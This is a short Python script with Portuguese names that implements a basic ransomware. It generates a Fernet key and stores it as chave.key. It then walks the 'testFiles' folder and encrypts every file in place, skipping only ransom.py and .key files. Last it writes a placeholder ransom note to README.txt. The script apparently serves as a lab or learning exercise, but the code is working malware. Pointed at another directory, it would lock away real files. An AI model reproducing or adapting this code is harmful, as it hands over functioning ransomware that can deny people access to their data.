from cryptography.fernet import Fernet
import os

def gerarChave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as f:
        f.write(chave)


def carregarChave():
    return open("chave.key", "rb").read()

def criptografarArquivo(arquivo, chave):
    _c = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dadosEncryptados = _c.encrypt(dados)
    with open(arquivo, "wb") as f:
        f.write(dadosEncryptados)

def encontrarArquivos(diretorio):
    lista  = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransom.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criarMensagemResgate():
    with open("README.txt", "w+") as file:
            file.write("alguma coisa")

def main():
    gerarChave()
    chave = carregarChave()
    arquivos = encontrarArquivos("testFiles")
    for arquivo in arquivos:
        criptografarArquivo(arquivo, chave)
    criarMensagemResgate()

if __name__ == "__main__":
    main()


        
